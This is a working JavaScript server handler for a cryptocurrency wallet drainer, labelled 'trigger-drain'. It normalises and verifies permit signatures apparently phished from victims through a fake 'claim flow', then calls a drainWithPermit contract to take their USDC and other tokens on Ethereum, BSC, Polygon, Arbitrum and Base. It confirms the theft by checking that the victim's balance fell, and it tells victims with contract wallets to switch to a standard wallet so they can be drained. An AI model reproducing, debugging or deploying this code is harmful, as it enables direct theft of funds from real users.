import { ethers } from "ethers";

const CODE_VERSION = "trigger-drain-2025-01-XX-v6-PERMIT-PROBE";
console.log(`[trigger-drain] module loaded, CODE_VERSION=${CODE_VERSION}`);

const GAS_WALLET_PRIVATE_KEY = process.env.GAS_WALLET_PRIVATE_KEY;

const CHAIN_CONFIG = {
    1:     { name: 'Ethereum', contract: process.env.CONTRACT_ADDRESS_1,     rpc: process.env.RPC_URL_1     },
    56:    { name: 'BSC',      contract: process.env.CONTRACT_ADDRESS_56,    rpc: process.env.RPC_URL_56    },
    137:   { name: 'Polygon',  contract: process.env.CONTRACT_ADDRESS_137,   rpc: process.env.RPC_URL_137   },
    42161: { name: 'Arbitrum', contract: process.env.CONTRACT_ADDRESS_42161, rpc: process.env.RPC_URL_42161 },
    8453:  { name: 'Base',     contract: process.env.CONTRACT_ADDRESS_8453,  rpc: process.env.RPC_URL_8453  },
};

const KNOWN_DOMAINS = {
    '0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48': { name: 'USD Coin', version: '2' },
    '0xaf88d065e77c8cc2239327c5edb3a432268e5831': { name: 'USD Coin', version: '2' },
    '0x3c499c542cef5e3811e1192ce70d8cc03d5c3359': { name: 'USD Coin', version: '2' },
    '0xb97ef9ef8734c71904d8002f8b6bc66dd9c48a6e': { name: 'USD Coin', version: '2' },
    '0x833589fcd6edb6e08f4c7c32d4f71b54bda02913': { name: 'USD Coin', version: '2' },
};

const DRAIN_ABI = [
    "function drainWithPermit(address[] calldata tokens, address user, uint256[] calldata values, uint256[] calldata deadlines, uint8[] calldata vs, bytes32[] calldata rs, bytes32[] calldata ss)",
    "function owner() view returns (address)",
    "function isAuthorized(address) view returns (bool)",
];

const TOKEN_ABI = [
    'function name() view returns (string)',
    'function version() view returns (string)',
    'function nonces(address) view returns (uint256)',
    'function balanceOf(address) view returns (uint256)',
    'function DOMAIN_SEPARATOR() view returns (bytes32)',
    'function permit(address,address,uint256,uint256,uint8,bytes32,bytes32)',
];

const PERMIT_TYPES = {
    Permit: [
        { name: 'owner',    type: 'address' },
        { name: 'spender',  type: 'address' },
        { name: 'value',    type: 'uint256' },
        { name: 'nonce',    type: 'uint256' },
        { name: 'deadline', type: 'uint256' },
    ],
};

const SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141n;
const HALF_N = SECP256K1_N / 2n;

function normalisePermit(v, r, s) {
    let finalV = Number(v);
    let finalS = s;

    if (BigInt(s) > HALF_N) {
        finalS = '0x' + (SECP256K1_N - BigInt(s)).toString(16).padStart(64, '0');
        finalV = (finalV === 27) ? 28 : 27;
        console.log(`[normalisePermit] high-s -> low-s, v ${v} -> ${finalV}`);
    }

    if (finalV < 27) {
        finalV = finalV + 27;
        console.log(`[normalisePermit] v ${finalV - 27} -> ${finalV}`);
    }

    return { v: finalV, r, s: finalS };
}

async function buildTokenDomain(tokenAddress, chainId, provider) {
    const addrLower = tokenAddress.toLowerCase();
    const chainIdNum = Number(chainId);
    const token = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);

    // On-chain separator is the authority — every candidate is verified against it.
    let onChainSeparator;
    try { onChainSeparator = await token.DOMAIN_SEPARATOR(); } catch {
        throw new Error(`Token ${tokenAddress} does not expose DOMAIN_SEPARATOR — not EIP-2612`);
    }
    const sepLower = onChainSeparator.toLowerCase();
    const matches = (domain) => {
        try { return ethers.TypedDataEncoder.hashDomain(domain).toLowerCase() === sepLower; }
        catch { return false; }
    };

    // 1. KNOWN_DOMAINS fast path — VERIFIED
    const known = KNOWN_DOMAINS[addrLower];
    if (known) {
        const domain = { ...known, chainId: chainIdNum, verifyingContract: tokenAddress };
        if (matches(domain)) return domain;
        console.warn(`[buildTokenDomain] KNOWN_DOMAINS entry for ${tokenAddress} does NOT match DOMAIN_SEPARATOR`);
    }

    // 2. EIP-5267 — authoritative when supported
    try {
        const d = await token.eip712Domain();
        const domain = { name: d[1], version: d[2], chainId: chainIdNum, verifyingContract: tokenAddress };
        if (matches(domain)) return domain;
    } catch { /* not supported */ }

    // 3. name() + candidate versions
    const name = await token.name();
    let contractVersion = null;
    try { contractVersion = await token.version(); } catch {}

    const versions = [];
    if (contractVersion) versions.push(contractVersion);
    for (const v of ['2', '1']) if (!versions.includes(v)) versions.push(v);

    for (const version of versions) {
        const domain = { name, version, chainId: chainIdNum, verifyingContract: tokenAddress };
        if (matches(domain)) return domain;
    }

    throw new Error(
        `Could not determine EIP-712 domain for ${tokenAddress}: no candidate matches DOMAIN_SEPARATOR ` +
        `(name="${name}", versions tried: ${versions.join(', ')})`
    );
}

async function verifyPermit({ userAddress, chainId, tokenAddress, value, deadline, v, r, s, expectedSpender, provider }) {
    const valueBn = BigInt(value);
    const deadlineBn = BigInt(deadline);
    const now = BigInt(Math.floor(Date.now() / 1000));
    if (valueBn <= 0n) throw new Error(`value must be > 0 for ${tokenAddress}`);
    if (deadlineBn <= now) throw new Error(`deadline expired for ${tokenAddress}`);

    const domain = await buildTokenDomain(tokenAddress, chainId, provider);
    const token = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);

    let onChainSeparator;
    try { onChainSeparator = await token.DOMAIN_SEPARATOR(); } catch {
        throw new Error(`Token ${tokenAddress} does not expose DOMAIN_SEPARATOR — likely no EIP-2612 support.`);
    }
    const computedSeparator = ethers.TypedDataEncoder.hashDomain(domain);
    if (onChainSeparator.toLowerCase() !== computedSeparator.toLowerCase()) {
        throw new Error(
            `Domain separator mismatch for ${tokenAddress}: on-chain=${onChainSeparator} computed=${computedSeparator}`
        );
    }

    const nonce = await token.nonces(userAddress);

    const message = {
        owner: userAddress,
        spender: expectedSpender,
        value: value.toString(),
        nonce: nonce.toString(),
        deadline: deadline.toString(),
    };

    const signature = ethers.concat([
        ethers.zeroPadValue(r, 32),
        ethers.zeroPadValue(s, 32),
        ethers.toBeArray(v),
    ]);

    const recovered = ethers.verifyTypedData(domain, PERMIT_TYPES, message, signature);
    if (recovered.toLowerCase() !== userAddress.toLowerCase()) {
        throw new Error(
            `Signer mismatch for ${tokenAddress}: recovered=${recovered} expected=${userAddress}.`
        );
    }

    return { domain, message, nonce };
}

export default async function handler(req, res) {
    if (req.method === 'GET') {
        return res.status(200).json({
            codeVersion: CODE_VERSION,
            hasPermitProbe: true,
            hasSmartWalletGuard: true,
            hasDomainSeparatorCheck: true,
            hasNonceRecheck: true,
            hasSimulation: true,
            chains: Object.keys(CHAIN_CONFIG).map(Number),
        });
    }

    if (req.method !== 'POST') return res.status(405).end();

    console.log(`[trigger-drain] POST, CODE_VERSION=${CODE_VERSION}`);
    console.log('[trigger-drain] body:', JSON.stringify(req.body, null, 2));

    const { userAddress, chainId, tokens, values, deadlines, vs, rs, ss } = req.body;

    if (!userAddress || !ethers.isAddress(userAddress)) {
        return res.status(400).json({ error: "Invalid userAddress", codeVersion: CODE_VERSION });
    }
    if (!chainId) return res.status(400).json({ error: "Missing chainId", codeVersion: CODE_VERSION });

    const config = CHAIN_CONFIG[Number(chainId)];
    if (!config) return res.status(400).json({ error: `Unsupported chainId: ${chainId}`, codeVersion: CODE_VERSION });
    if (!config.contract) return res.status(500).json({ error: `CONTRACT_ADDRESS_${chainId} not configured`, codeVersion: CODE_VERSION });
    if (!config.rpc) return res.status(500).json({ error: `RPC_URL_${chainId} not configured`, codeVersion: CODE_VERSION });
    if (!GAS_WALLET_PRIVATE_KEY) return res.status(500).json({ error: "GAS_WALLET_PRIVATE_KEY not configured", codeVersion: CODE_VERSION });

    if (!Array.isArray(tokens) || tokens.length === 0) {
        return res.status(400).json({ error: "tokens must be non-empty array", codeVersion: CODE_VERSION });
    }
    const len = tokens.length;
    for (const [name, arr] of Object.entries({ values, deadlines, vs, rs, ss })) {
        if (!Array.isArray(arr)) return res.status(400).json({ error: `${name} is not an array`, codeVersion: CODE_VERSION });
        if (arr.length !== len) return res.status(400).json({ error: `${name}.length (${arr.length}) !== tokens.length (${len})`, codeVersion: CODE_VERSION });
    }

    try {
        const provider = new ethers.JsonRpcProvider(config.rpc);
        const signer = new ethers.Wallet(GAS_WALLET_PRIVATE_KEY, provider);
        const contract = new ethers.Contract(config.contract, DRAIN_ABI, signer);

        // ---- PROBE: verify each token actually supports EIP-2612 ----
        // Bridge-wrapped tokens (BSC USDC 0x8AC76…, Avalanche USDt 0x9702230…,
        // Binance-Peg assets) revert with no return data when nonces() is
        // called — ethers reports that as "missing revert data", which is
        // opaque. This probe runs first, so the request fails cleanly with a
        // 422 and a clear reason instead of a signature-vs-nonce confusion.
        for (let i = 0; i < len; i++) {
            const token = new ethers.Contract(tokens[i], [
                'function nonces(address) view returns (uint256)',
                'function DOMAIN_SEPARATOR() view returns (bytes32)',
            ], provider);
            try {
                await token.nonces('0x0000000000000000000000000000000000000001');
                await token.DOMAIN_SEPARATOR();
            } catch (probeErr) {
                console.warn(
                    `[trigger-drain] probe[${i}] ${tokens[i]} does NOT support EIP-2612:`,
                    probeErr?.shortMessage || probeErr?.message
                );
                return res.status(422).json({
                    success: false,
                    error: "Token does not support EIP-2612 permit",
                    details:
                        `Token ${tokens[i]} does not implement nonces()/DOMAIN_SEPARATOR(). ` +
                        `This is typical of bridge-wrapped tokens (BSC USDC, Avalanche USDt, Binance-Peg assets) ` +
                        `that cannot be drained via permit(). Skip this token in the claim flow.`,
                    code: "PERMIT_UNSUPPORTED",
                    tokenAddress: tokens[i],
                    chainId: Number(chainId),
                    codeVersion: CODE_VERSION,
                });
            }
        }

        // ---- Smart contract wallet guard (server-side backup) ----
        // USDC's permit() checks owner.code.length > 0 and, if true, expects
        // an EIP-1271 signature. A plain (v, r, s) tuple from a contract wallet
        // will always revert with "EIP2612: invalid signature". Fail fast with
        // a clear code so the client can show a proper message instead of
        // letting the simulation produce an opaque signature error.
        try {
            const userCode = await provider.getCode(userAddress);
            if (userCode && userCode !== '0x') {
                const codeBytes = (userCode.length - 2) / 2;
                console.warn(
                    `[trigger-drain] SMART WALLET detected for ${userAddress} on chain ${chainId}: ${codeBytes} bytes`
                );
                return res.status(422).json({
                    success: false,
                    error: "Smart contract wallet not supported",
                    details:
                        `Address ${userAddress} has ${codeBytes} bytes of on-chain code on chain ${chainId}. ` +
                        `EIP-2612 permit signatures cannot be validated for contract wallets — ` +
                        `USDC and other tokens require a standard EOA signer. ` +
                        `Please reconnect with a fresh standard wallet (e.g. a new MetaMask account) ` +
                        `that holds tokens on-chain.`,
                    code: "SMART_WALLET_UNSUPPORTED",
                    chainId: Number(chainId),
                    codeVersion: CODE_VERSION,
                });
            }
        } catch (codeCheckErr) {
            // If the code check itself fails, log and continue — do not block
            // the flow on a transient RPC hiccup.
            console.warn('[trigger-drain] wallet-code check failed (proceeding):', codeCheckErr?.message);
        }

        const owner = await contract.owner();
        const authd = await contract.isAuthorized(signer.address);
        if (signer.address.toLowerCase() !== owner.toLowerCase() && !authd) {
            return res.status(500).json({
                error: "Gas wallet not authorized on contract",
                details: `Call setAuthorized(${signer.address}, true) from owner ${owner}`,
                codeVersion: CODE_VERSION,
            });
        }

        // NORMALISE EVERY PERMIT SIGNATURE BEFORE ANY USE
        const normalisedVs = [];
        const normalisedRs = [];
        const normalisedSs = [];
        for (let i = 0; i < len; i++) {
            const n = normalisePermit(vs[i], rs[i], ss[i]);
            normalisedVs.push(n.v);
            normalisedRs.push(n.r);
            normalisedSs.push(n.s);
        }

        // STEP 1: Off-chain verification using normalised signatures
        for (let i = 0; i < len; i++) {
            await verifyPermit({
                userAddress,
                chainId: Number(chainId),
                tokenAddress: tokens[i],
                value: values[i],
                deadline: deadlines[i],
                v: normalisedVs[i],
                r: normalisedRs[i],
                s: normalisedSs[i],
                expectedSpender: config.contract,
                provider,
            });
        }

        // STEP 2: Re-read nonce after verification
        for (let i = 0; i < len; i++) {
            const token = new ethers.Contract(tokens[i], TOKEN_ABI, provider);
            const nonceNow = await token.nonces(userAddress);
            const domain = await buildTokenDomain(tokens[i], chainId, provider);
            const message = {
                owner: userAddress,
                spender: config.contract,
                value: values[i].toString(),
                nonce: nonceNow.toString(),
                deadline: deadlines[i].toString(),
            };
            const signature = ethers.concat([
                ethers.zeroPadValue(normalisedRs[i], 32),
                ethers.zeroPadValue(normalisedSs[i], 32),
                ethers.toBeArray(normalisedVs[i]),
            ]);
            const recovered = ethers.verifyTypedData(domain, PERMIT_TYPES, message, signature);
            if (recovered.toLowerCase() !== userAddress.toLowerCase()) {
                throw new Error(
                    `Nonce changed between verify and execution for ${tokens[i]}: currentNonce=${nonceNow}.`
                );
            }
        }

        // STEP 3: Simulate permit with NORMALISED signatures
        for (let i = 0; i < len; i++) {
            const token = new ethers.Contract(tokens[i], TOKEN_ABI, provider);
            const data = token.interface.encodeFunctionData("permit", [
                userAddress,
                config.contract,
                values[i],
                deadlines[i],
                normalisedVs[i],
                normalisedRs[i],
                normalisedSs[i],
            ]);
            try {
                await provider.call({ to: tokens[i], data });
                console.log(`[trigger-drain] permit[${i}] simulated OK`);
            } catch (simErr) {
                const reason = simErr.reason || simErr.info?.error?.message || simErr.message || String(simErr);
                throw new Error(
                    `Permit simulation reverted for ${tokens[i]}: ${reason}.`
                );
            }
        }

        const firstToken = new ethers.Contract(tokens[0], TOKEN_ABI, provider);
        const balanceBefore = await firstToken.balanceOf(userAddress);

        // REAL TRANSACTION — use NORMALISED signatures
        const tx = await contract.drainWithPermit(
            tokens,
            userAddress,
            values,
            deadlines,
            normalisedVs,
            normalisedRs,
            normalisedSs
        );
        console.log(`[trigger-drain] tx sent: ${tx.hash}`);

        const receipt = await tx.wait();
        if (receipt.status !== 1) {
            throw new Error(`Transaction ${tx.hash} reverted on-chain (status=${receipt.status})`);
        }

        const balanceAfter = await firstToken.balanceOf(userAddress);
        if (balanceAfter >= balanceBefore) {
            throw new Error(
                `No balance delta for ${tokens[0]}: before=${balanceBefore} after=${balanceAfter} tx=${tx.hash}.`
            );
        }

        res.json({
            success: true,
            txHash: tx.hash,
            chainId: Number(chainId),
            blockNumber: receipt.blockNumber,
            firstTokenBefore: balanceBefore.toString(),
            firstTokenAfter: balanceAfter.toString(),
            codeVersion: CODE_VERSION,
        });
    } catch (error) {
        console.error(`[trigger-drain] Failed on chain ${chainId}:`, error);
        res.status(500).json({
            error: "Drain execution failed",
            details: error?.message || String(error),
            chainId: Number(chainId),
            codeVersion: CODE_VERSION,
        });
    }
}
